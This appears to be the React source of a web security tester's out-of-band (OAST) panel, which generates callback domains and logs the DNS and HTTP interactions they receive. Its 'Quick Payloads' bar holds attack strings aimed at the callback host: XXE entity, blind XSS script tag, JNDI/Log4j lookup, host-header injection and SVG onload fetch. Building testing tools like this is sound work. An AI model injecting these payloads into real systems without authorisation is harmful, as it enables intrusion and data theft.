import { useState, useEffect, useCallback, useMemo } from "react";
import { api, on, OASTInteraction, OASTPayloadRecord, OASTStatusView, copyText } from "../lib/api";
import { notify } from "../lib/toast";
import ResizableSplit from "./ResizableSplit";
import ContextMenu, { ContextMenuItem } from "./ContextMenu";
import Icon from "./Icon";
import SelectMenu from "./SelectMenu";

function parseHttpRequest(raw: string) {
  if (!raw) return { method: "GET", path: "/", proto: "HTTP/1.1", headers: [] as [string, string][], body: "" };
  const parts = raw.split("\r\n\r\n");
  const headerBlock = parts[0] || "";
  const body = parts.slice(1).join("\r\n\r\n");
  const lines = headerBlock.split("\r\n");
  const firstLine = lines[0] || "";
  const tokens = firstLine.split(" ");
  const method = tokens[0] || "GET";
  const path = tokens[1] || "/";
  const proto = tokens[2] || "HTTP/1.1";

  const headers: [string, string][] = [];
  for (let i = 1; i < lines.length; i++) {
    const colon = lines[i].indexOf(":");
    if (colon !== -1) {
      headers.push([lines[i].slice(0, colon).trim(), lines[i].slice(colon + 1).trim()]);
    }
  }
  return { method, path, proto, headers, body };
}

export default function OASTView() {
  const [interactions, setInteractions] = useState<OASTInteraction[]>([]);
  const [currentPayload, setCurrentPayload] = useState<string>("");
  const [payloadHistory, setPayloadHistory] = useState<OASTPayloadRecord[]>([]);
  const [generating, setGenerating] = useState(false);
  const [polling, setPolling] = useState(false);
  const [copiedFormat, setCopiedFormat] = useState<string | null>(null);
  const [selected, setSelected] = useState<OASTInteraction | null>(null);
  const [detailTab, setDetailTab] = useState<"request" | "headers" | "response" | "meta">("request");
  const [status, setStatus] = useState<OASTStatusView | null>(null);
  const [configOpen, setConfigOpen] = useState(false);
  const [serverUrlInput, setServerUrlInput] = useState("oast.live");
  const [tokenInput, setTokenInput] = useState("");
  const [autoPoll, setAutoPoll] = useState(true);
  const [searchFilter, setSearchFilter] = useState("");
  const [protoFilter, setProtoFilter] = useState<"all" | "http" | "dns" | "smtp">("all");
  const [ctx, setCtx] = useState<{ x: number; y: number; item: OASTInteraction } | null>(null);
  const [localAddr, setLocalAddr] = useState("127.0.0.1:0");
  const [localDnsAddr, setLocalDnsAddr] = useState("");
  const [localStatusCode, setLocalStatusCode] = useState(200);
  const [localBody, setLocalBody] = useState("OK (VEXAR Local OAST)");
  const [localBound, setLocalBound] = useState("");

  const updatePayload = useCallback((domain: string) => {
    setCurrentPayload(domain);
    if (domain) {
      try {
        localStorage.setItem("vexar_oast_payload", domain);
      } catch {}
    }
  }, []);

  const refreshInteractions = useCallback(async () => {
    try {
      const list = await api.oastGetInteractions();
      setInteractions(list || []);
      api.oastGetPayloads().then(setPayloadHistory).catch(() => {});
      const st = await api.oastGetStatus();
      setStatus(st);
      if (st.activePayload) {
        updatePayload(st.activePayload);
      } else {
        const saved = localStorage.getItem("vexar_oast_payload");
        if (saved && !currentPayload) {
          updatePayload(saved);
        }
      }
    } catch {
      // Backend not yet ready
    }
  }, [currentPayload, updatePayload]);

  useEffect(() => {
    // Restore saved payload on initial mount
    const saved = localStorage.getItem("vexar_oast_payload");
    if (saved) setCurrentPayload(saved);

    void refreshInteractions();

    const unsub = on("oast:interaction", (item: OASTInteraction) => {
      setInteractions((prev) => {
        if (prev.some((x) => x.id === item.id)) return prev;
        return [item, ...prev];
      });
      notify(`OAST callback received (${(item.protocol || "DNS").toUpperCase()}) from ${item.remoteAddr || item.clientIp || "remote"}`, "info");
    });
    return unsub;
  }, [refreshInteractions]);

  const handleGenerate = async () => {
    setGenerating(true);
    try {
      const res = await api.oastGeneratePayload("manual");
      updatePayload(res.domain);
      api.oastGetPayloads().then(setPayloadHistory).catch(() => {});
      const st = await api.oastGetStatus();
      setStatus(st);
      notify("Generated new OAST callback payload", "ok");
    } catch (e: any) {
      notify("Failed to generate payload: " + String(e?.message ?? e), "error");
    } finally {
      setGenerating(false);
    }
  };

  const handlePollNow = async () => {
    setPolling(true);
    try {
      const count = await api.oastPoll();
      const list = await api.oastGetInteractions();
      setInteractions(list || []);
      api.oastGetPayloads().then(setPayloadHistory).catch(() => {});
      const st = await api.oastGetStatus();
      setStatus(st);
      notify(`Poll complete: ${count} total interaction(s) recorded.`, "ok");
    } catch (e: any) {
      notify("Poll error: " + String(e?.message ?? e), "warn");
    } finally {
      setPolling(false);
    }
  };

  const handleCopy = async (format: "raw" | "http" | "https") => {
    if (!currentPayload) return;
    let textToCopy = currentPayload;
    if (format === "http") textToCopy = `http://${currentPayload}`;
    if (format === "https") textToCopy = `https://${currentPayload}`;

    await copyText(textToCopy);
    setCopiedFormat(format);
    notify(`Copied ${format.toUpperCase()} payload to clipboard`, "ok");
    setTimeout(() => setCopiedFormat(null), 2000);
  };

  const handleCopyCheat = async (type: string, snippet: string) => {
    await copyText(snippet);
    notify(`Copied ${type} payload snippet to clipboard`, "ok");
  };

  const handleClear = async () => {
    await api.oastClear();
    setInteractions([]);
    setSelected(null);
    notify("Cleared OAST interaction log", "info");
  };

  const handleSaveConfig = async () => {
    try {
      await api.oastConfigure(serverUrlInput.trim(), tokenInput.trim(), autoPoll);
      setConfigOpen(false);
      const st = await api.oastGetStatus();
      setStatus(st);
      notify(`OAST reconfigured: ${serverUrlInput}`, "ok");
    } catch (e: any) {
      notify("Configuration error: " + String(e?.message ?? e), "error");
    }
  };

  const handleSendToRepeater = async (target: OASTInteraction | null = selected) => {
    if (!target) return;
    const proto = (target.protocol || "http").toLowerCase();
    const scheme = proto.includes("https") ? "https" : "http";
    const host = target.remoteAddr || "oast.live";
    const raw = target.rawRequest || `GET / HTTP/1.1\r\nHost: ${currentPayload || host}\r\nUser-Agent: VEXAR/1.0\r\nAccept: */*\r\n\r\n`;
    try {
      await api.repeaterNewTab(scheme, host, raw);
      notify("Sent interaction request to Repeater tab", "ok");
    } catch (e: any) {
      notify("Failed to send to Repeater: " + String(e?.message ?? e), "error");
    }
  };

  const counts = useMemo(() => {
    let http = 0;
    let dns = 0;
    let smtp = 0;
    for (const it of interactions) {
      const p = (it.protocol || "dns").toLowerCase();
      if (p.startsWith("http")) http++;
      else if (p === "dns") dns++;
      else if (p === "smtp") smtp++;
    }
    return { all: interactions.length, http, dns, smtp };
  }, [interactions]);

  const filteredInteractions = useMemo(() => {
    return interactions.filter((it) => {
      const p = (it.protocol || "dns").toLowerCase();
      if (protoFilter === "http" && !p.startsWith("http")) return false;
      if (protoFilter === "dns" && p !== "dns") return false;
      if (protoFilter === "smtp" && p !== "smtp") return false;

      if (!searchFilter) return true;
      const q = searchFilter.toLowerCase();
      const ip = (it.remoteAddr || it.clientIp || "").toLowerCase();
      const query = (it.qName || it.rawQuery || it.rawRequest || "").toLowerCase();
      const rule = (it.ruleId || it.correlationId || "").toLowerCase();
      return ip.includes(q) || query.includes(q) || rule.includes(q) || p.includes(q);
    });
  }, [interactions, protoFilter, searchFilter]);

  const parsedHttp = useMemo(() => {
    if (!selected || (selected.protocol && !selected.protocol.toLowerCase().startsWith("http"))) {
      return null;
    }
    return parseHttpRequest(selected.rawRequest || "");
  }, [selected]);

  const ctxMenuItems: ContextMenuItem[] = useMemo(() => {
    if (!ctx) return [];
    const it = ctx.item;
    const proto = (it.protocol || "dns").toLowerCase();
    const isHttp = proto.startsWith("http");
    const addr = it.remoteAddr || it.clientIp || "";
    const payload = it.rawRequest || it.rawQuery || `DNS ${it.qType || it.queryType || "A"} ${it.qName || ""}`;
    return [
      ...(isHttp
        ? [{
          label: "Send to Repeater",
          icon: "repeat" as const,
          onClick: () => void handleSendToRepeater(it),
        }]
        : []),
      {
        label: "Copy Query / Request",
        icon: "copy" as const,
        onClick: async () => {
          await copyText(payload);
          notify("Copied interaction payload", "ok");
        },
      },
      ...(addr
        ? [
          {
            label: "Copy Remote Address",
            onClick: async () => {
              await copyText(addr);
              notify(`Copied ${addr}`, "ok");
            },
          },
          {
            label: `Filter by ${addr}`,
            onClick: () => setSearchFilter(addr),
          },
        ]
        : []),
      ...(searchFilter
        ? [
          { separator: true } as ContextMenuItem,
          { label: "Clear Filter", onClick: () => setSearchFilter("") },
        ]
        : []),
    ];
  }, [ctx, searchFilter]);

  return (
    <div className="split-v oast-view">
      {/* Top Application Toolbar */}
      <div className="toolbar workbench-bar">
        <Icon name="radio" size={14} />
        <b>Out-of-Band (OAST)</b>
        <span className="pill mono">{status?.serverUrl || "oast.live"}</span>
        <span className="row" style={{ gap: 6, marginLeft: 4 }}>
          <span className={"status-dot" + (status?.running ? " on" : "")} style={{ marginRight: 0 }} />
          <span className="dim">{status?.running ? "Connected, listening for callbacks" : "Idle"}</span>
        </span>
        <span className="grow" />
        <button type="button" className="primary" onClick={handleGenerate} disabled={generating}>
          <Icon name="radio" size={13} /> {generating ? "Generating..." : "Generate OAST Payload"}
        </button>
        <button type="button" onClick={handlePollNow} disabled={polling} title="Poll server immediately for new interactions">
          <Icon name="replay" size={13} /> {polling ? "Polling..." : "Poll Now"}
        </button>
        <button type="button" aria-pressed={configOpen} onClick={() => setConfigOpen(!configOpen)} title="Configure OAST server and auto-poll">
          <Icon name="settings" size={13} /> Server Config
        </button>
        <button type="button" onClick={handleClear} disabled={interactions.length === 0} title="Clear all recorded interactions">
          <Icon name="trash" size={13} /> Clear History
        </button>
      </div>

      {/* Configuration Strip */}
      {configOpen && (
        <div className="workbench-feedback col" style={{ gap: 8 }}>
          <div className="row" style={{ justifyContent: "space-between", alignItems: "center" }}>
            <b>OAST / Interactsh Server Settings</b>
            <button type="button" className="btn-subtle" onClick={() => setConfigOpen(false)}>Close</button>
          </div>
          <div className="row wrap" style={{ gap: 10, alignItems: "flex-end" }}>
            <label className="field grow">
              <span>Server Host / Domain</span>
              <input
                type="text"
                value={serverUrlInput}
                onChange={(e) => setServerUrlInput(e.target.value)}
                placeholder="oast.live or custom.domain"
              />
            </label>
            <label className="field grow">
              <span>Server Token (Optional)</span>
              <input
                type="password"
                value={tokenInput}
                onChange={(e) => setTokenInput(e.target.value)}
                placeholder="Leave blank for public servers"
              />
            </label>
            <label className={`check-pill ${autoPoll ? "checked" : ""}`} style={{ marginBottom: 1 }}>
              <input type="checkbox" checked={autoPoll} onChange={(e) => setAutoPoll(e.target.checked)} />
              <span>Auto-poll every 5 seconds</span>
            </label>
            <button type="button" className="primary" onClick={handleSaveConfig}>Save &amp; Reconnect</button>
          </div>
          <div className="row wrap" style={{ gap: 10, alignItems: "flex-end", borderTop: "1px solid var(--border)", paddingTop: 8 }}>
            <label className="field">
              <span>Local HTTP Listener (Air-gap)</span>
              <input type="text" className="mono" value={localAddr} onChange={(e) => setLocalAddr(e.target.value)} placeholder="127.0.0.1:0" />
            </label>
            <label className="field">
              <span>Local DNS UDP (Optional)</span>
              <input type="text" className="mono" value={localDnsAddr} onChange={(e) => setLocalDnsAddr(e.target.value)} placeholder="127.0.0.1:5353" />
            </label>
            <label className="field" style={{ width: 95 }}>
              <span>HTTP Status</span>
              <input type="number" value={localStatusCode} onChange={(e) => setLocalStatusCode(Number(e.target.value) || 200)} />
            </label>
            <label className="field grow">
              <span>Custom Responder Body</span>
              <input type="text" className="mono" value={localBody} onChange={(e) => setLocalBody(e.target.value)} />
            </label>
            {localBound ? (
              <button
                type="button"
                className="danger"
                onClick={async () => {
                  await api.stopOASTLocal();
                  setLocalBound("");
                  notify("Local OAST listener stopped.", "info");
                }}
              >
                Stop Local ({localBound})
              </button>
            ) : (
              <button
                type="button"
                onClick={async () => {
                  try {
                    const st = await api.startOASTLocal({
                      enabled: true,
                      httpAddr: localAddr,
                      dnsAddr: localDnsAddr,
                      statusCode: localStatusCode,
                      headers: { "Content-Type": "text/plain", "Access-Control-Allow-Origin": "*" },
                      body: localBody,
                    });
                    setLocalBound(st.httpAddr);
                    updatePayload(st.httpAddr);
                    notify(`Local OAST listener running on http://${st.httpAddr}/`, "ok");
                  } catch (e: any) {
                    notify(String(e?.message ?? e), "error");
                  }
                }}
              >
                Start Local Listener
              </button>
            )}
          </div>
        </div>
      )}

      {/* Callback Payload Bar */}
      <div className="oast-payload-bar col">
        <div className="row oast-domain-row">
          <span className="oast-section-label">Callback Domain</span>
          <input
            type="text"
            readOnly
            className="mono grow oast-domain-input"
            value={currentPayload || "No payload generated yet. Click 'Generate OAST Payload' above."}
          />
          <button type="button" className="oast-copy-btn" disabled={!currentPayload} onClick={() => handleCopy("raw")} title="Copy fully qualified domain name (FQDN)">
            <Icon name={copiedFormat === "raw" ? "check" : "copy"} size={14} /> {copiedFormat === "raw" ? "Copied" : "Copy FQDN"}
          </button>
          <button type="button" className="oast-copy-btn" disabled={!currentPayload} onClick={() => handleCopy("http")} title="Copy http:// URL">
            <Icon name={copiedFormat === "http" ? "check" : "copy"} size={14} /> {copiedFormat === "http" ? "Copied" : "Copy http://"}
          </button>
          <button type="button" className="oast-copy-btn" disabled={!currentPayload} onClick={() => handleCopy("https")} title="Copy https:// URL">
            <Icon name={copiedFormat === "https" ? "check" : "copy"} size={14} /> {copiedFormat === "https" ? "Copied" : "Copy https://"}
          </button>
        </div>

        {currentPayload && (
          <div className="oast-snippets-bar row wrap">
            <span className="oast-section-label">Quick Payloads</span>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("HTTP URL", `http://${currentPayload}/`)} title={`http://${currentPayload}/`}>
              <Icon name="copy" size={12} /> HTTP URL
            </button>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("HTTPS URL", `https://${currentPayload}/`)} title={`https://${currentPayload}/`}>
              <Icon name="copy" size={12} /> HTTPS URL
            </button>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("cURL", `curl -i http://${currentPayload}/`)} title={`curl -i http://${currentPayload}/`}>
              <Icon name="copy" size={12} /> cURL
            </button>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("DNS nslookup", `nslookup ${currentPayload}`)} title={`nslookup ${currentPayload}`}>
              <Icon name="copy" size={12} /> nslookup
            </button>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("DNS dig", `dig +short ${currentPayload}`)} title={`dig +short ${currentPayload}`}>
              <Icon name="copy" size={12} /> dig
            </button>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("XXE Entity", `<!DOCTYPE r [<!ENTITY xxe SYSTEM "http://${currentPayload}/">]><r>&xxe;</r>`)} title={`<!DOCTYPE r [<!ENTITY xxe SYSTEM "http://${currentPayload}/">]><r>&xxe;</r>`}>
              <Icon name="copy" size={12} /> XXE Entity
            </button>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("Blind XSS", `<script src="https://${currentPayload}/x.js"></script>`)} title={`<script src="https://${currentPayload}/x.js"></script>`}>
              <Icon name="copy" size={12} /> Blind XSS
            </button>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("JNDI", `\${jndi:ldap://${currentPayload}/a}`)} title={`\${jndi:ldap://${currentPayload}/a}`}>
              <Icon name="copy" size={12} /> JNDI / Log4j
            </button>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("Host Header", `X-Forwarded-Host: ${currentPayload}`)} title={`X-Forwarded-Host: ${currentPayload}`}>
              <Icon name="copy" size={12} /> Host Header
            </button>
            <button type="button" className="oast-snippet-btn mono" onClick={() => handleCopyCheat("SVG onload", `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://${currentPayload}/s')"/>`)} title={`<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://${currentPayload}/s')"/>`}>
              <Icon name="copy" size={12} /> SVG Callback
            </button>
          </div>
        )}
      </div>

      {/* Main Interactions Split */}
      <ResizableSplit
        direction="vertical"
        storageKey="oast.split"
        initialSize={48}
        first={
          <div className="split-v">
            <div className="toolbar workbench-bar">
              <nav className="workbench-views" aria-label="Interaction protocol filters">
                <button type="button" aria-pressed={protoFilter === "all"} onClick={() => setProtoFilter("all")}>
                  All ({counts.all})
                </button>
                <button type="button" aria-pressed={protoFilter === "http"} onClick={() => setProtoFilter("http")}>
                  HTTP ({counts.http})
                </button>
                <button type="button" aria-pressed={protoFilter === "dns"} onClick={() => setProtoFilter("dns")}>
                  DNS ({counts.dns})
                </button>
                {counts.smtp > 0 && (
                  <button type="button" aria-pressed={protoFilter === "smtp"} onClick={() => setProtoFilter("smtp")}>
                    SMTP ({counts.smtp})
                  </button>
                )}
              </nav>
              <span className="grow" />
              <input
                type="search"
                aria-label="Filter interactions"
                placeholder="Filter by address, domain, query, or rule"
                value={searchFilter}
                onChange={(e) => setSearchFilter(e.target.value)}
                style={{ width: 240 }}
              />
              <span className="dim mono">{filteredInteractions.length.toLocaleString()} of {interactions.length.toLocaleString()} interactions</span>
            </div>

            <div className="table-scroll-container">
              <table className="hist-table" style={{ minWidth: 640, tableLayout: "fixed" }}>
                <thead>
                  <tr>
                    <th style={{ width: 48 }}>#</th>
                    <th style={{ width: 84 }}>Type</th>
                    <th style={{ width: 150 }}>Remote Address</th>
                    <th>Query / Request</th>
                    <th style={{ width: 135 }}>Rule / Correlation</th>
                    <th style={{ width: 115 }}>Timestamp</th>
                  </tr>
                </thead>
                <tbody>
                  {filteredInteractions.length === 0 ? (
                    <tr>
                      <td colSpan={6} className="empty">
                        {interactions.length === 0
                          ? "No interactions recorded yet. Generate a payload, inject it into an outbound target, and click 'Poll Now' or wait for auto-poll."
                          : "No interactions matched the filter criteria."}
                      </td>
                    </tr>
                  ) : (
                    filteredInteractions.map((it, idx) => {
                      const isSelected = selected?.id === it.id;
                      const proto = (it.protocol || "dns").toUpperCase();
                      const isDns = proto === "DNS";
                      const isHttp = proto === "HTTP" || proto === "HTTPS";
                      const ip = it.remoteAddr || it.clientIp || "—";
                      const queryText = isDns
                        ? `${it.qType || it.queryType || "A"} ${it.qName || it.rawQuery || ""}`
                        : (it.rawRequest?.split("\r\n")[0] || `${proto} callback`);

                      return (
                        <tr
                          key={it.id || idx}
                          className={isSelected ? "sel" : ""}
                          onClick={() => setSelected(it)}
                          onContextMenu={(e) => {
                            e.preventDefault();
                            setSelected(it);
                            setCtx({ x: e.clientX, y: e.clientY, item: it });
                          }}
                          style={{ cursor: "pointer" }}
                        >
                          <td className="dim mono">{idx + 1}</td>
                          <td>
                            <span
                              className="pill"
                              style={{
                                color: isDns ? "var(--accent)" : isHttp ? "var(--ok)" : "var(--text)",
                              }}
                            >
                              {proto}
                            </span>
                          </td>
                          <td className="mono">{ip}</td>
                          <td className="mono sitemap-truncate">{queryText}</td>
                          <td>
                            {it.ruleId || it.correlationId ? (
                              <span className="pill">{it.ruleId || it.correlationId}</span>
                            ) : (
                              <span className="dim">—</span>
                            )}
                          </td>
                          <td className="dim">
                            {it.timestamp ? new Date(it.timestamp).toLocaleTimeString() : "—"}
                          </td>
                        </tr>
                      );
                    })
                  )}
                </tbody>
              </table>
            </div>
          </div>
        }
        second={
          selected ? (
            <div className="split-v">
              <div className="toolbar workbench-bar">
                <b>Interaction Details</b>
                <span className="pill">{selected.protocol?.toUpperCase()}</span>
                <span className="mono dim">{selected.remoteAddr || selected.clientIp}</span>
                <nav className="workbench-views" aria-label="Interaction detail view">
                  {parsedHttp && (
                    <button type="button" aria-pressed={detailTab === "headers"} onClick={() => setDetailTab("headers")}>
                      Overview &amp; Headers ({parsedHttp.headers.length})
                    </button>
                  )}
                  <button type="button" aria-pressed={detailTab === "request"} onClick={() => setDetailTab("request")}>
                    {parsedHttp ? "Raw Wire Request" : "Raw DNS Query"}
                  </button>
                  {selected.rawResponse && (
                    <button type="button" aria-pressed={detailTab === "response"} onClick={() => setDetailTab("response")}>
                      Server Response
                    </button>
                  )}
                  <button type="button" aria-pressed={detailTab === "meta"} onClick={() => setDetailTab("meta")}>
                    Properties
                  </button>
                </nav>
                <span className="grow" />
                {parsedHttp && (
                  <button type="button" onClick={() => void handleSendToRepeater(selected)} title="Send captured HTTP interaction to Repeater tab">
                    <Icon name="replay" size={12} /> Send to Repeater
                  </button>
                )}
                <button
                  type="button"
                  onClick={() => {
                    copyText(selected.rawRequest || selected.rawQuery || "");
                    notify("Copied raw interaction payload", "ok");
                  }}
                  title="Copy raw interaction"
                >
                  <Icon name="copy" size={12} /> Copy
                </button>
                <button type="button" onClick={() => setSelected(null)} title="Close Inspector">
                  <Icon name="x" size={12} />
                </button>
              </div>

              <div className="pane pad">
                {detailTab === "headers" && parsedHttp && (
                  <div className="col" style={{ gap: 12 }}>
                    <div className="row settings-notice">
                      <span className="method">{parsedHttp.method}</span>
                      <span className="mono">{parsedHttp.path}</span>
                      <span className="dim mono">{parsedHttp.proto}</span>
                    </div>

                    <table className="hist-table" style={{ minWidth: 0 }}>
                      <thead>
                        <tr>
                          <th style={{ width: 220 }}>Header Name</th>
                          <th>Header Value</th>
                        </tr>
                      </thead>
                      <tbody>
                        {parsedHttp.headers.map(([k, v], i) => (
                          <tr key={i}>
                            <td className="mono">{k}</td>
                            <td className="mono" style={{ whiteSpace: "normal", wordBreak: "break-all" }}>{v}</td>
                          </tr>
                        ))}
                      </tbody>
                    </table>

                    {parsedHttp.body && (
                      <div className="col" style={{ gap: 6 }}>
                        <span className="dim">Request Body ({parsedHttp.body.length} bytes)</span>
                        <pre className="mono callout" style={{ margin: 0, whiteSpace: "pre-wrap" }}>
                          {parsedHttp.body}
                        </pre>
                      </div>
                    )}
                  </div>
                )}

                {detailTab === "request" && (
                  <pre className="mono callout" style={{ margin: 0, whiteSpace: "pre-wrap", overflowX: "auto" }}>
                    {selected.rawRequest || selected.rawQuery || `DNS Query Type: ${selected.qType || selected.queryType || "A"}\nQuery Name: ${selected.qName || "—"}`}
                  </pre>
                )}

                {detailTab === "response" && (
                  <pre className="mono callout" style={{ margin: 0, whiteSpace: "pre-wrap", overflowX: "auto" }}>
                    {selected.rawResponse || "No response recorded."}
                  </pre>
                )}

                {detailTab === "meta" && (
                  <div className="ca-grid">
                    <div className="ca-field">
                      <span className="dim">Remote Address / Resolver</span>
                      <span className="mono">{selected.remoteAddr || selected.clientIp || "—"}</span>
                    </div>
                    <div className="ca-field">
                      <span className="dim">Protocol Type</span>
                      <span className="mono">{(selected.protocol || "DNS").toUpperCase()}</span>
                    </div>
                    <div className="ca-field">
                      <span className="dim">Correlation Token / Rule</span>
                      <span className="mono">{selected.correlationId || selected.ruleId || "—"}</span>
                    </div>
                    <div className="ca-field">
                      <span className="dim">Recorded Timestamp</span>
                      <span className="mono">{selected.timestamp ? new Date(selected.timestamp).toLocaleString() : "—"}</span>
                    </div>
                    {selected.qName && (
                      <div className="ca-field ca-field-wide">
                        <span className="dim">Queried Domain FQDN</span>
                        <span className="mono">{selected.qName}</span>
                      </div>
                    )}
                    {selected.decodedData && (
                      <div className="ca-field ca-field-wide">
                        <span className="dim">Decoded DNS Subdomain Data</span>
                        <span className="mono" style={{ color: "var(--accent)", fontWeight: 600 }}>{selected.decodedData}</span>
                      </div>
                    )}
                    {payloadHistory.length > 0 && (
                      <div className="ca-field ca-field-wide">
                        <span className="dim">Recent Generated Callback Domains ({payloadHistory.length})</span>
                        <SelectMenu
                          ariaLabel="Recent OAST payloads"
                          value={currentPayload}
                          className="mono"
                          options={payloadHistory.map((p) => ({
                            value: p.domain,
                            label: `${p.domain} (${p.ruleId})`,
                          }))}
                          onChange={updatePayload}
                        />
                      </div>
                    )}
                  </div>
                )}
              </div>
            </div>
          ) : (
            <div className="pane pad dim" style={{ display: "grid", placeItems: "center" }}>
              Select any interaction row in the table above to inspect headers, DNS queries, and metadata.
            </div>
          )
        }
      />

      {ctx && <ContextMenu x={ctx.x} y={ctx.y} items={ctxMenuItems} onClose={() => setCtx(null)} />}
    </div>
  );
}
